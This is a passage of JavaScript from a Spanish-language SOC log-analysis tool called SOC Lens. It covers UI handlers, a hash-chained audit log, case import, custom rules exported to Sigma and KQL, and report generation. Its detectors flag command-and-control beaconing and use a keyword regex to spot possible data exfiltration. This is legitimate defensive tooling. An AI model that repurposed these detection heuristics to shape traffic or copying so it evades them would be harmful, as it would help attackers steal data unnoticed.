        else if (a === 'prev') { sbPausePlay(); sbSetPlayStep((SB.play.i < 0 ? 0 : SB.play.i - 1)); }
        else if (a === 'next') { sbPausePlay(); sbSetPlayStep(Math.min(SB.play.steps.length - 1, (SB.play.i < 0 ? -1 : SB.play.i) + 1)); }
        return;
      }
      const ps = e.target.closest('[data-play-step]');
      if (ps) { sbPausePlay(); sbSetPlayStep(+ps.dataset.playStep); return; }
      const z = e.target.closest('[data-zoom]'); if (z) { const v = z.dataset.zoom; SB.zoom = clamp(SB.zoom * (v === '+' ? 1.25 : 0.8), 0.4, 3); renderSbMap(); return; }
      if (e.target.closest('[data-fit]')) { SB.zoom = 1; SB.px = 0; SB.py = 0; SB.pos = {}; renderSbMap(); return; }
      if (e.target.closest('[data-png]')) { downloadSvgPng($('sbSvg'), `mapa_${SB.inc || 'incidente'}_${stamp()}.png`); return; }
      const m = e.target.closest('[data-mark]'); if (m) { sbTogglePendiente(m.dataset.mark); sbRefresh(); return; }
      const lf = e.target.closest('[data-listfilter]'); if (lf) { exitPlay(); SB.listFilter = lf.dataset.listfilter; SB.sel = lf.dataset.listfilter; renderSbList(); renderSbInfo(); return; }
      if (e.target.closest('[data-clearlist]')) { SB.listFilter = null; renderSbList(); return; }
      if (e.target.closest('[data-clearsel]')) { exitPlay(); SB.evt = null; SB.edge = null; SB.sel = null; sbRefresh(); return; }
      const ev = e.target.closest('[data-ev]'); if (ev) { exitPlay(); SB.evt = +ev.dataset.ev; SB.edge = null; SB.sel = null; sbRefresh(); return; }
      const nd = e.target.closest('[data-node]'); if (nd) { exitPlay(); SB.sel = nd.dataset.node; SB.edge = null; SB.evt = null; SB.listFilter = SB.sel; sbRefresh(); return; }
      const ed = e.target.closest('[data-edge]'); if (ed) { exitPlay(); SB.edge = ed.dataset.edge; SB.sel = null; SB.evt = null; sbRefresh(); return; }
    });
  })();

  /* atajos */
  document.addEventListener('keydown', (e) => {
    if (e.key === 'Escape') {
      if (!$('modal').hidden) closeModal();
      else if (document.body.classList.contains('nav-open')) closeNav();
      return;
    }
    const t = e.target;
    if (t && ((t.matches && t.matches('input,textarea,select')) || t.isContentEditable)) return;
    if (e.key === '/') { e.preventDefault(); if (analyzed) { showTab('explo'); $('q').focus(); } }
    if (e.key === '?') { e.preventDefault(); helpModal(); }
  });
}
function helpModal() {
  openModal('Guía rápida de SOC Lens', `
    <div class="doc">
      <p>Flujo recomendado: <b>carga → revisa calidad y mapeo → dashboard → incidentes → triage → informe</b>.</p>
      <h3>1. Carga</h3>
      <p>Arrastra un .xlsx, .xls o .csv. Se procesan todas las hojas y se busca la fila de encabezado. Si una columna no se detecta, corrígela en <b>Ajustes → Mapeo</b>.</p>
      <h3>2. Interpretación</h3>
      <ul>
        <li><b>Hallazgo:</b> una regla que coincide con uno o más eventos.</li>
        <li><b>Incidente:</b> hallazgos conectados por entidad y ventana de tiempo.</li>
        <li><b>Riesgo:</b> 0–100, combina severidades, acceso exitoso, origen externo y activos críticos.</li>
        <li><b>Evidencias:</b> se guarda una muestra; el total se conserva en los conteos.</li>
      </ul>
      <h3>3. Secuencia y mapa</h3>
      <p>En <b>MITRE ATT&amp;CK</b> pulsa <b>Reproducir</b> para recorrer el ataque completo en orden cronológico. Cada salto muestra en un cuadro el proceso o acción ejecutada, la cuenta, la ruta y el cambio observado; abajo se acumulan cuentas comprometidas, movimientos laterales y cambios.</p>
      <h3>4. Correlación</h3>
      <p>La constelación pone en el centro una cuenta, equipo o IP (puedes cambiarlo). Arrastra los nodos para reubicarlos y usa <b>Ajustar</b> para volver a la estrella. La leyenda lateral explica el color de cada línea y las identidades. Clic en un nodo abre su <b>ficha</b> con riesgo, relaciones, pasos del atacante, hallazgos y eventos. <b>Ver movimientos</b> dibuja la ruta numerada; clic en un número o tarjeta abre el proceso del paso.</p>
      <h3>5. Explorador</h3>
      <p>Campos: <code>user:</code>, <code>ip:</code>, <code>host:</code>, <code>dest:</code>, <code>dept:</code>, <code>eid:</code>, <code>sev:</code>, <code>cat:</code>, <code>sheet:</code>, <code>flag:si|no</code>. Usa <code>-</code> para excluir y comillas para frases.</p>
      <h3>6. Informe</h3>
      <p>Elige <b>Ejecutivo</b> para una persona no técnica (resumen, riesgo, ruta crítica y acciones) o <b>Técnico completo</b> para evidencia, MITRE e IoC. El diagrama muestra solo señales críticas/altas y la línea de movimiento lateral esencial.</p>
      <h3>7. Asistente IA</h3>
      <p>Funciona en modo local sin enviar nada. Para preguntas libres elige proveedor: Claude, OpenAI, Gemini, DeepSeek, Mistral, OpenRouter u Ollama local. La key se queda en esta pestaña.</p>
      <h3>8. Datos y privacidad</h3>
      <p>El archivo no se sube. Se guardan en <code>localStorage</code> el triage, las notas, el playbook, la contención, las verificaciones de hallazgos, el relevo de turno, los cambios conocidos, las fichas de equipo, las listas IOC locales, el último nombre de analista escrito (solo como sugerencia), la configuración, la lista de activos y la referencia de entidades (solo nombres). El triage, la contención y la verificación se guardan por hash del archivo; los activos y la referencia, en este navegador. El asistente local no envía nada; la IA y los enlaces externos son opt-in.</p>
      <h3>9. Límites</h3>
      <p>Análisis basado en reglas, sin correlación con EDR, AD o reputación externa automática. Las fechas se interpretan en la hora local del navegador. Valida siempre antes de contener o cerrar.</p>
      <h3>Atajos</h3>
      <p><code>/</code> buscar · <code>?</code> ayuda · <code>Esc</code> cerrar.</p>
    </div>`);
}

/* ---------- init ---------- */
/* ===================== v14: casos, bitácora, reglas, comportamiento y plantilla Word ===================== */
let AUDIT = [];
const AUDIT_MAX = 1000;
const TPL_SEC = { resumen:'Resumen ejecutivo', graficas:'Gráficas', incidentes:'Incidentes', hallazgos:'Hallazgos', plan:'Plan de acción', ioc:'Indicadores de compromiso', recomendaciones:'Recomendaciones' };
const RULE_FIELDS = { user:'Usuario', ip:'IP origen', host:'Equipo', eid:'Event ID', action:'Acción', proc:'Proceso / comando', logon:'Tipo de logon', detail:'Detalle' };
const RULE_OPS = { contiene:'contiene', igual:'es igual a', empieza:'empieza con', regex:'coincide con (regex)' };
let xDraft = { name:'', sev:'Medio', mode:'y', groupBy:'user', minCount:1, conds:[{ field:'proc', op:'contiene', value:'' }] };

/* ---------- Bitácora ---------- */
function auditLoad(){ AUDIT = DS_KEY ? (lsGet('audit:' + DS_KEY, []) || []) : []; }
let auditChain = Promise.resolve();
const utf8Buf = (txt) => Uint8Array.from(unescape(encodeURIComponent(txt)), (c) => c.charCodeAt(0)).buffer;
const auditHashOf = async (p, t, acc, det) => { const txt = [p, t, acc, det].join('|'); return (await sha256(utf8Buf(txt))) || fnv(txt); };
function auditLog(acc, det){
  if (!DS_KEY) return;
  const entry = { t: new Date().toISOString(), acc: String(acc), det: String(det || '').slice(0, 300) };
  auditChain = auditChain.then(async () => {
    const last = [...AUDIT].reverse().find((x) => x.h);
    entry.p = last ? last.h : 'inicio';
    entry.h = await auditHashOf(entry.p, entry.t, entry.acc, entry.det);
    AUDIT.push(entry);
    if (AUDIT.length > AUDIT_MAX) AUDIT = AUDIT.slice(-AUDIT_MAX);
    lsSet('audit:' + DS_KEY, AUDIT);
  }).catch(() => {});
}
async function auditVerify(){
  let issues = 0, legacy = 0, imported = 0, firstBad = -1;
  for (let i = 0; i < AUDIT.length; i++) {
    const x = AUDIT[i];
    if (x.imp) { imported++; continue; }
    if (!x.h) { legacy++; continue; }
    const prev = AUDIT[i - 1];
    const linkOk = i === 0 || !prev || prev.imp || !prev.h || x.p === prev.h;
    const hashOk = (await auditHashOf(x.p, x.t, x.acc, x.det)) === x.h;
    if (!linkOk || !hashOk) { issues++; if (firstBad < 0) firstBad = i; }
  }
  return { ok: issues === 0, issues, firstBad, legacy, imported, total: AUDIT.length };
}
const VERIF_TIPOS = ['Sin verificar', 'Revisión de logs', 'Contacto con el usuario', 'Contacto con el dueño del activo', 'Consulta en el SIEM', 'Otro'];
function findingLabel(key){ const f = FINDINGS.find((x) => x.key === key); return f ? `${f.id} ${f.title}` : key; }

/* ---------- Casos: guardar, cargar y compartir ---------- */
async function caseImport(file){
  if (!analyzed) { toast('Carga primero el mismo archivo fuente y después importa el caso.', 'warn', 7000); return; }
  let data;
  try {
    const txt = typeof file.text === 'function' ? await file.text() : await new Promise((res, rej) => { const fr = new FileReader(); fr.onload = () => res(fr.result); fr.onerror = rej; fr.readAsText(file); });
    data = JSON.parse(txt);
  } catch (_) { toast('El archivo no es un caso válido (JSON).', 'warn', 6000); return; }
  if (data && data.formato === 'soc-lens-caso-cifrado') {
    const pass = window.prompt('Contraseña del caso:', '');
    if (!pass) return;
    try { data = JSON.parse(await descifrarCaso(data, pass)); }
    catch (_) { toast('Contraseña incorrecta o archivo dañado.', 'err', 7000); return; }
  }
  if (!data || data.formato !== 'soc-lens-caso' || typeof data.triage !== 'object') { toast('Formato de caso no reconocido.', 'warn', 6000); return; }
  if (data.dsKey !== DS_KEY) { toast('Este caso pertenece a otro archivo. Carga el mismo archivo fuente para importarlo.', 'warn', 8000); return; }
  if (!confirm('Importar el caso reemplazará el triage, playbook, notas y marcas de este archivo. ¿Continuar?')) return;
  TRI = data.triage || {}; PB = data.playbook || {}; NOTES = data.notas || { inc:{}, ev:{}, sb:{} }; MARKS = data.marcas || {}; CONT = data.contencion || {}; lsSet('cont:' + DS_KEY, CONT);
  RELEVO = data.relevo || {}; lsSet('relevo:' + DS_KEY, RELEVO);
  lsSet('triage:' + DS_KEY, TRI); lsSet('pb:' + DS_KEY, PB); lsSet('notes:' + DS_KEY, NOTES); lsSet('marks:' + DS_KEY, MARKS);
  const keys = new Set(AUDIT.map((a) => a.t + '|' + a.acc));
  (Array.isArray(data.bitacora) ? data.bitacora : []).forEach((a) => { if (a && !keys.has(a.t + '|' + a.acc)) AUDIT.push({ ...a, imp: true }); });
  if (AUDIT.length > AUDIT_MAX) AUDIT = AUDIT.slice(-AUDIT_MAX);
  lsSet('audit:' + DS_KEY, AUDIT);
  auditLog('Caso importado', file.name);
  markDirty('dash','inc','triage','ent','rep','mitre','ioc','grafo','explo');
  renderTab(currentTab()); updateSideStats(); renderExtras();
  toast('Caso importado. Triage, playbook, notas y bitácora están actualizados.', 'ok');
}

/* ---------- Reglas personalizadas ---------- */
function rulesGet(){ const r = lsGet('rules', []); return Array.isArray(r) ? r : []; }
function rulesSet(arr){ lsSet('rules', arr); }
function describeRule(r){
  const sep = r.mode === 'o' ? ' o ' : ' y ';
  const c = (r.conds || []).map((x) => `${RULE_FIELDS[x.field] || x.field} ${RULE_OPS[x.op] || x.op} "${x.value}"`).join(sep);
  return c + (r.minCount > 1 ? ` (al menos ${r.minCount} por ${({ user:'usuario', ip:'IP', host:'equipo' })[r.groupBy] || 'usuario'})` : '');
}
function compileRule(rule){
  const preds = (rule.conds || []).filter((c) => c.value !== '' && c.value != null).map((c) => {
    const t = String(c.value).toLowerCase();
    if (c.op === 'regex') {
      let re = null; try { re = new RegExp(String(c.value), 'i'); } catch (_) {}
      return (e) => !!re && re.test(String(e[c.field] ?? ''));
    }
    return (e) => {
      const v = String(e[c.field] ?? '').toLowerCase();
      if (c.op === 'igual') return v === t;
      if (c.op === 'empieza') return v.startsWith(t);
      return v.includes(t);
    };
  });
  const any = rule.mode === 'o';
  return (e) => preds.length > 0 && (any ? preds.some((p) => p(e)) : preds.every((p) => p(e)));
}
function detectCustom(list){
  const out = [];
  rulesGet().filter((r) => r && r.enabled !== false && Array.isArray(r.conds) && r.conds.length).forEach((rule) => {
    const pred = compileRule(rule);
    let evs = list.filter(pred);
    if (!evs.length) return;
    if (rule.minCount > 1) {
      const g = {}; const k = rule.groupBy || 'user';
      evs.forEach((e) => { const kk = e[k] || '?'; (g[kk] = g[kk] || []).push(e); });
      evs = Object.values(g).filter((a) => a.length >= rule.minCount).flat();
      if (!evs.length) return;
    }
    out.push(mkFinding({
      cat:'Regla personalizada', tactic:'Other', mitre:[], sev: rule.sev || 'Medio',
      title:`Regla: ${rule.name || 'sin nombre'}`,
      desc:`${evs.length} evento(s) cumplen la regla "${rule.name || ''}".`,
      justification:`Coincide con las condiciones definidas por el analista: ${describeRule(rule)}.`,
      accion: rule.accion || 'Revisar los eventos y decidir si es actividad legítima.'
    }, evs));
  });
  return out;
}
function ruleToSigma(rule){
  const lvl = { 'Crítico':'critical', 'Alto':'high', 'Medio':'medium', 'Bajo':'low' }[rule.sev] || 'medium';
  const map = { user:'User', ip:'IpAddress', host:'Computer', eid:'EventID', action:'Message', proc:'CommandLine', logon:'LogonType', detail:'Message' };
  const conds = rule.conds || [];
  const line = (c) => {
    const mod = c.op === 'contiene' ? '|contains' : c.op === 'empieza' ? '|startswith' : c.op === 'regex' ? '|re' : '';
    return `${map[c.field] || c.field}${mod}: '${String(c.value).replace(/'/g, "''")}'`;
  };
  let det;
  if (rule.mode === 'o' && conds.length > 1) {
    det = conds.map((c, i) => `  sel${i+1}:\n    ${line(c)}`).join('\n') + `\n  condition: ${conds.map((_, i) => 'sel' + (i+1)).join(' or ')}`;
  } else {
    det = `  selection:\n${conds.map((c) => '    ' + line(c)).join('\n')}\n  condition: selection`;
  }
  return `title: ${rule.name || 'Regla SOC Lens'}\nstatus: experimental\ndescription: Generada desde SOC Lens. Revisar los nombres de campo según la fuente de logs.\nlogsource:\n  product: windows\ndetection:\n${det}\nlevel: ${lvl}\n`;
}
function ruleToKql(rule){
  const map = { user:'Account', ip:'IpAddress', host:'Computer', eid:'EventID', action:'Activity', proc:'CommandLine', logon:'LogonType', detail:'Activity' };
  const join = rule.mode === 'o' ? '\n    or ' : '\n    and ';
  const where = (rule.conds || []).map((c) => {
    const f = map[c.field] || c.field, v = String(c.value).replace(/"/g, '\\"');
    if (c.op === 'contiene') return `${f} contains "${v}"`;
    if (c.op === 'empieza') return `${f} startswith "${v}"`;
    if (c.op === 'regex') return `${f} matches regex "${v}"`;
    return `${f} == "${v}"`;
  }).join(join);
  const grp = rule.groupBy === 'ip' ? 'IpAddress' : rule.groupBy === 'host' ? 'Computer' : 'Account';
  return `SecurityEvent\n| where ${where || 'true'}` + (rule.minCount > 1 ? `\n| summarize Eventos = count() by ${grp}\n| where Eventos >= ${rule.minCount}` : '');
}

/* ---------- Comportamiento: actividad periódica y exfiltración con línea base por usuario ---------- */
function detectBeacon(list){
  const out = [], g = {};
  list.forEach((e) => {
    if (!e.ts || e.aprox) return;
    const src = e.ip || hostOf(e) || '?';
    const k = src + '|' + (e.user || '') + '|' + (e.proc || e.action || '') + (e.dest ? '|' + e.dest : '');
    (g[k] = g[k] || []).push(e);
  });
  Object.entries(g).forEach(([k, arr]) => {
    if (arr.length < 8) return;
    arr.sort((a, b) => a.ts - b.ts);
    const iv = []; for (let i = 1; i < arr.length; i++) iv.push((arr[i].ts - arr[i-1].ts) / 1000);
    const mean = iv.reduce((a, b) => a + b, 0) / iv.length;
    if (!(mean >= 5 && mean <= 3600)) return;
    const sd = Math.sqrt(iv.reduce((a, b) => a + (b - mean) ** 2, 0) / iv.length);
    const cv = sd / mean;
    if (cv >= 0.2) return;
    const [src, user, what, dest] = k.split('|');
    out.push(mkFinding({
      cat:'Comportamiento periódico', tactic:'Command and Control', mitre:['T1071'], sev:'Medio',
      title:`Actividad periódica desde ${src}${dest ? ' hacia ' + dest : ''}`,
      desc:`${arr.length} eventos con intervalo promedio de ${Math.round(mean)} s y variación de ${(cv*100).toFixed(0)}%. Cuenta: ${user || 'no identificada'}. Proceso u origen: ${what || 'no identificado'}. Destino: ${dest || 'no disponible en el archivo'}.`,
      justification: dest ? 'Una actividad que se repite con intervalos casi idénticos hacia un mismo destino puede ser una tarea programada o un monitoreo legítimo, o la señal de un programa que contacta regularmente a su servidor de control (beaconing). Esta evaluación incluye el destino, así que es más precisa.' : 'Una actividad que se repite con intervalos casi idénticos puede ser una tarea programada o un monitoreo legítimo, o la señal de un programa que contacta regularmente a su servidor de control (beaconing). El archivo no trae destino de la conexión, así que la evidencia es indicativa.',
      accion:'Confirmar si existe una tarea programada o un agente de monitoreo para ese origen. Si no existe, revisar el proceso y a qué destino se conecta.'
    }, arr));
  });
  return out;
}
const EXFIL_RE = /copi|download|descarg|export|compart|share|upload|subi|archivo|file|objeto|acceso a/i;
function detectExfil(list){
  const out = [], byUser = {};
  list.forEach((e) => {
    if (!e.user || !e.ts || e.aprox) return;
    if (!EXFIL_RE.test(`${e.action} ${e.proc}`)) return;
    const day = fmt(e.ts).slice(0, 10);
    ((byUser[e.user] = byUser[e.user] || {})[day] = byUser[e.user][day] || []).push(e);
  });
  const BL = lsGet('baseline', {}) || {};
  Object.entries(byUser).forEach(([user, days]) => {
    const hist = BL[user] || {};
    Object.keys(days).forEach((d) => { hist[d] = days[d].length; });
    const trimmed = {};
    Object.keys(hist).sort().slice(-60).forEach((k) => { trimmed[k] = hist[k]; });
    BL[user] = trimmed;
  });
  lsSet('baseline', BL);
  Object.entries(byUser).forEach(([user, days]) => {
    const hist = BL[user] || {};
    const dk = Object.keys(hist);
    if (dk.length < 3) return;
    const counts = dk.map((d) => hist[d]).sort((a, b) => a - b);
    const median = counts[Math.floor(counts.length / 2)];
    const thr = Math.max(20, 3 * median);
    Object.keys(days).forEach((d) => {
      const arr = days[d];
      if (arr.length < thr) return;
      const off = arr.filter((e) => e.ts.getHours() < CFG.horaInicio || e.ts.getHours() >= CFG.horaFin).length;
      out.push(mkFinding({
        cat:'Posible exfiltración', tactic:'Other', mitre:['T1567'], sev: off ? 'Alto' : 'Medio',
        title:`Volumen inusual de acceso a archivos: ${user} (${d})`,
        desc:`${arr.length} eventos de acceso, copia o descarga ese día. Su mediana en días habituales es ${median} (basada en ${dk.length} día(s) de historial).${off ? ` ${off} de ellos fuera de horario laboral.` : ''}`,
        justification:'Un usuario que accede o copia muchos más archivos que de costumbre puede estar sacando información. Puede ser también un respaldo o una tarea legítima. Se compara contra la propia línea base de la cuenta, guardada en este navegador.',
        accion:'Confirmar con el usuario qué necesitaba hacer ese día y revisar a dónde se copiaron los archivos.'
      }, arr));
    });
  });
  return out;
}

const IOC_EN = { IP: 'IP addresses', Usuario: 'Users', Equipo: 'Hosts', URL: 'URLs', Dominio: 'Domains', Hash: 'Hashes' };
/* ---------- Plantilla Word ---------- */
function tplGet(){
  const t = lsGet('tpl', {}) || {};
  return { idioma: t.idioma === 'en' ? 'en' : 'es', entidad: t.entidad || '', logo: t.logo || '', secciones: Object.assign({ resumen:true, graficas:true, incidentes:true, hallazgos:true, plan:true, ioc:true, recomendaciones:true }, t.secciones || {}) };
}
function tplSet(patch){ lsSet('tpl', Object.assign(tplGet(), patch)); }
/* ---------- v20: informe en español o inglés (etiquetas y estructura; el contenido generado por el motor sigue en español) ---------- */
const I18N = {
  es: { ent:'Entidad', fuente:'Fuente', gen:'Generado', clas:'Clasificación', uso:'Uso interno', tit:'Informe técnico de seguridad', res:'1. Resumen ejecutivo', graf:'Gráficas', inc:'2. Incidentes', dec:'Decisión sugerida', hall:'3. Hallazgos', que:'Qué pasó', porque:'Por qué esta criticidad', rem:'Remediación', plan:'4. Plan de acción', ioc:'5. Indicadores de compromiso', rec:'6. Recomendaciones', pag:'Página', de:'de', dirTit:'Resumen para dirección', nivel:'Nivel de riesgo', hacer:'Qué hacer ahora', princ:'Hallazgos principales', conf:'Confianza', quien:'Quién decide', quienTxt:'La contención la decide el responsable de seguridad. Si hay datos personales o servicios críticos afectados, se pide aprobación de dirección.', foot:'Las conclusiones se basan solo en los registros analizados. Los hallazgos de confianza "Indirecta" necesitan validación antes de actuar.', conf_d:'Directa', conf_m:'Media', conf_i:'Indirecta', sin:'Sin incidentes.', nohall:'No se detectaron hallazgos.', nota:'', sevs:{'Crítico':'Crítico','Alto':'Alto','Medio':'Medio','Bajo':'Bajo'}, fases:{'Contención':'Contención','Preservación de evidencia':'Preservación de evidencia','Investigación':'Investigación','Recuperación':'Recuperación','Prevención y documentación':'Prevención y documentación'}, niveles:{'Crítico':'Urgente: hay que actuar hoy.','Alto':'Alto: requiere atención en las próximas horas.','Medio':'Medio: revisar en los próximos días.','Bajo':'Bajo: monitorear.','Sin hallazgos':'Sin hallazgos relevantes con las reglas actuales.'} },
  en: { ent:'Organization', fuente:'Source', gen:'Generated', clas:'Classification', uso:'Internal use only', tit:'Security technical report', res:'1. Executive summary', graf:'Charts', inc:'2. Incidents', dec:'Suggested decision', hall:'3. Findings', que:'What happened', porque:'Why this severity', rem:'Remediation', plan:'4. Action plan', ioc:'5. Indicators of compromise', rec:'6. Recommendations', pag:'Page', de:'of', dirTit:'Summary for management', nivel:'Risk level', hacer:'What to do now', princ:'Main findings', conf:'Confidence', quien:'Who decides', quienTxt:'Containment is decided by the security lead. If personal data or critical services are affected, management approval is required.', foot:'Conclusions rely only on the analyzed records. Findings with "Indirect" confidence need validation before acting.', conf_d:'Direct', conf_m:'Medium', conf_i:'Indirect', sin:'No incidents.', nohall:'No findings were detected.', nota:'', sevs:{'Crítico':'Critical','Alto':'High','Medio':'Medium','Bajo':'Low'}, fases:{'Contención':'Containment','Preservación de evidencia':'Evidence preservation','Investigación':'Investigation','Recuperación':'Recovery','Prevención y documentación':'Prevention and documentation'}, niveles:{'Crítico':'Urgent: act today.','Alto':'High: needs attention in the next few hours.','Medio':'Medium: review in the coming days.','Bajo':'Low: monitor.','Sin hallazgos':'No significant findings with the current rules.'} }
};
/* El idioma de informes (Word, PDF, Markdown, CSV) sigue el idioma de la interfaz; withLang puede forzarlo durante la generación. */
const idiomaActual = () => (window.__soclensLang || (window.isUiEn && window.isUiEn() ? 'en' : 'es'));
/* Idioma de exportación: PDF, Markdown y CSV siguen el ajuste "Idioma del informe" mientras se generan. */
function withLang(lang, fn) { const prev = window.__soclensLang; window.__soclensLang = lang; try { return fn(); } finally { window.__soclensLang = prev; } }
async function withLangAsync(lang, fn) { const prev = window.__soclensLang; window.__soclensLang = lang; try { return await fn(); } finally { window.__soclensLang = prev; } }
const BI = (es, en) => (isUiEn() ? en : es);
const csvHead = (arr) => arr.map((x) => withLang(idiomaActual(), () => tr(x)));
const TX = (lang) => I18N[lang] || I18N.es;
function confLabel(c, lang){ const L = TX(lang); return c === 'Directa' ? L.conf_d : c === 'Indirecta' ? L.conf_i : c === 'Media' ? L.conf_m : (c || ''); }
function buildWordHtml(){
  const t = tplGet(), s = t.secciones, e = esc, lang = idiomaActual(), L = TX(lang);
  const ent = (t.entidad || '').trim() || entidadNombre();
  const sevTxt = (x) => L.sevs[x] || x;
  const EN = lang === 'en';
  const dec = (i) => (EN ? decideEn(i) : decide(i));
  const narr = (i) => (EN ? narrativaEn(i) : narrativa(i));
  const fases = (i) => (EN ? planFasesEn(i) : planFases(i));
  const recs = EN ? RECS_EN : RECS;
  const p = [`<h1>${e(L.tit)}</h1>`];
  if (/^data:image\/(png|jpeg|gif|webp);base64,[A-Za-z0-9+\/=]+$/.test(String(t.logo || ''))) p.push(`<p><img src="${e(t.logo)}" alt="Logo" data-style="max-height:70pt"></p>`);
  p.push(`<p><b>${e(L.ent)}:</b> ${e(ent)}<br><b>${e(L.fuente)}:</b> ${e(srcName || '—')}<br><b>${e(L.gen)}:</b> ${e(fmt(new Date()))}<br><b>${e(L.clas)}:</b> ${e(L.uso)}</p>`);
  if (lang === 'en' && L.nota) p.push(`<p><i>${e(L.nota)}</i></p>`);
  if (s.resumen) p.push(`<h2>${e(L.res)}</h2><p>${e(iaResumen || (EN ? execSummaryTextEn() : resumenBase()))}</p>`);
  if (s.resumen) p.push(`<h2>${e(EN ? 'Response times' : 'Tiempos de respuesta')}</h2>${tiemposResumen(lang)}`);
  if (s.graficas) {
    const imgs = [sevConfig, topConfig, trendConfig].map((f) => { try { return chartPng(f()); } catch (_) { return null; } }).filter((u) => u && /^data:image\//.test(u));
    if (imgs.length) p.push(`<h2>${e(L.graf)}</h2>` + imgs.map((u) => `<p><img src="${e(u)}" data-style="width:600px"></p>`).join(''));
  }
  if (s.incidentes) { p.push(`<h2>${e(L.inc)}</h2>`); INCIDENTS.forEach((i) => { const d = dec(i); p.push(`<h3>${e(i.id)} · ${e(EN ? incidentTitleEn(i) : i.title)} (${e(sevTxt(i.sev))})</h3><p>${e(narr(i))}</p><p><b>${e(L.dec)}:</b> ${e(d.nivel)}. ${e(d.accion)}</p>`); }); }
  if (s.hallazgos) { p.push(`<h2>${e(L.hall)}</h2>`); FINDINGS.forEach((f) => { const x = EN ? findingEn(f) : { title: f.title, desc: f.desc, justification: f.justification, accion: f.accion }; p.push(`<h3>${e(f.id)} · [${e(sevTxt(f.sev))}] ${e(x.title)}</h3><p><b>${e(L.que)}:</b> ${e(x.desc)}</p><p><b>${e(L.porque)}:</b> ${e(x.justification)}</p><p><b>${e(L.rem)}:</b> ${e(x.accion || '')}</p>`); }); }
  if (s.plan) { p.push(`<h2>${e(L.plan)}</h2>`); INCIDENTS.forEach((i) => { p.push(`<h3>${e(i.id)} · ${e(EN ? incidentTitleEn(i) : i.title)}</h3>`); fases(i).forEach(([fase, items]) => p.push(`<p><b>${e(L.fases[fase] || fase)}</b></p><ul>${items.map((x) => `<li>${e(x)}</li>`).join('')}</ul>`)); }); }
  if (s.ioc) { p.push(`<h2>${e(L.ioc)}</h2>`); Object.entries(IOC).forEach(([k, v]) => { if (Array.isArray(v)) p.push(`<p><b>${e(EN ? (IOC_EN[k] || k) : k)}:</b> ${e(v.slice(0, 200).join(', ') || '—')}</p>`); }); }
  if (s.recomendaciones) p.push(`<h2>${e(L.rec)}</h2><ul>${recs.map((x) => `<li>${e(x)}</li>`).join('')}</ul>`);
  const cab = `<div data-style="mso-element:header" id="h1"><p data-style="text-align:right;font-size:9pt;color:#64748b">${e(ent)} · ${e(L.uso)} · ${e(srcName || '')}</p></div>`;
  const pie = `<div data-style="mso-element:footer" id="f1"><p data-style="text-align:center;font-size:9pt;color:#64748b">${e(L.pag)} <span data-style="mso-field-code:' PAGE '"></span> ${e(L.de)} <span data-style="mso-field-code:' NUMPAGES '"></span></p></div>`;
  return `<!DOCTYPE html><html lang="${lang}" xmlns:o="urn:schemas-microsoft-com:office:office" xmlns:w="urn:schemas-microsoft-com:office:word" xmlns="http://www.w3.org/TR/REC-html40"><head><meta charset="utf-8"><title>${e(L.tit)}</title><style>body{font-family:Calibri,Arial,sans-serif;font-size:11pt}h1{color:#0f172a}h2{color:#1e3a5f}</style></head><body>${cab}${pie}${p.join('\n')}</body></html>`;
}
function hojaDirectivosHtml(){
  const lang = idiomaActual(), L = TX(lang), e = esc;
  const r = generalRisk(), top = INCIDENTS[0], pa = prioritizedActions();
  const nivel = L.niveles[r.general] || '';
  const EN = lang === 'en';
  const fs = FINDINGS.slice(0, 5);
  return `<div id="hojaDir" class="hoja" lang="${lang}">
    <div class="hoja-top"><b>${e(L.dirTit)} · ${e(L.uso)}</b><span>${e(fmt(new Date()))}</span></div>
    <h1>${e(top ? (EN ? incidentTitleEn(top) : plainIncidentTitle(top)) : (EN ? 'No incidents' : 'Sin incidentes'))}</h1>
    <div class="hoja-riesgo ${e(r.general)}"><b>${e(L.nivel)}: ${e(L.sevs[r.general] || r.general)}.</b> ${e(nivel)}</div>
    ${graficasHoja(lang)}
    <h3>${e(L.que)}</h3><p>${e(EN ? execSummaryTextEn() : execSummaryText())}</p>
    <h3>${e(L.hacer)}</h3><ol>${(EN ? remediacionEn(top || {findings:[],hasSuccess:false,sev:'Bajo'}).contener : pa.now).slice(0, 3).map((x) => `<li>${e(x)}</li>`).join('')}</ol>
    <h3>${e(L.princ)}</h3>
    ${fs.map((f) => { const x = EN ? findingEn(f) : { title: f.title }; return `<div class="hoja-h"><b>[${e(L.sevs[f.sev] || f.sev)}] ${e(x.title)}</b> <span class="muted">${e(L.conf)}: ${e(confLabel(f.confianza || confianzaDe(f), lang))}</span><p>${e(EN ? explicacionSimpleEn(f) : (f.explicacion || explicacionSimple(f)))}</p></div>`; }).join('') || `<p>${e(L.nohall)}</p>`}
    <h3>${e(L.quien)}</h3><p>${e(L.quienTxt)}</p>
    <div class="hoja-foot">${e(L.foot)}</div>
  </div>`;
}
function exportWord(){
  if (!analyzed) { toast('Primero analiza un archivo.', 'warn'); return; }
  download(`informe_${String(srcName || 'caso').replace(/[^\w.-]+/g, '_')}.doc`, '\ufeff' + buildWordHtml(), 'application/msword;charset=utf-8');
  auditLog('Informe exportado', 'Word');
  toast('Informe Word generado.', 'ok');
}

/* ---------- Panel de extras (pestaña Ajustes) ---------- */
function renderExtras(){
  const box = $('extrasAjustes'); if (!box) return;
  const rules = rulesGet(), tpl = tplGet();
  const auditRows = AUDIT.slice(-200).reverse().map((a) => `<tr><td>${e_(fmtIso(a.t))}</td><td>${e_(a.acc)}</td><td>${e_(a.det)}</td></tr>`).join('');
  box.innerHTML = `
    <div class="card"><h2>Casos: guardar, compartir y bitácora</h2>
      <p class="muted small">El caso incluye triage, playbook, notas, marcas y la bitácora de cambios. Se vincula al hash del archivo fuente, así que solo se puede importar sobre el mismo archivo.</p>
      <div class="row start"><input type="password" id="xCasePass" placeholder="Contraseña (opcional, mín. 8)" aria-label="Contraseña para cifrar el caso" data-style="min-width:220px"><button class="btn sm" id="xCaseExp" type="button">⬇ Guardar caso (.json)</button><button class="ghost sm" id="xCaseImp" type="button">⬆ Cargar caso</button><input type="file" id="xCaseFile" accept=".json,application/json" hidden></div>
      <h3>Bitácora (últimos 200 cambios)</h3>
      <p class="muted small" id="xAuditState"></p>
      <div class="wrap" data-style="max-height:260px;overflow:auto">${auditRows ? `<table><thead><tr><th>Fecha y hora</th><th>Acción</th><th>Detalle</th></tr></thead><tbody>${auditRows}</tbody></table>` : '<span class="muted">Sin cambios registrados todavía.</span>'}</div>
    </div>
    <div class="card"><h2>Reglas personalizadas</h2>
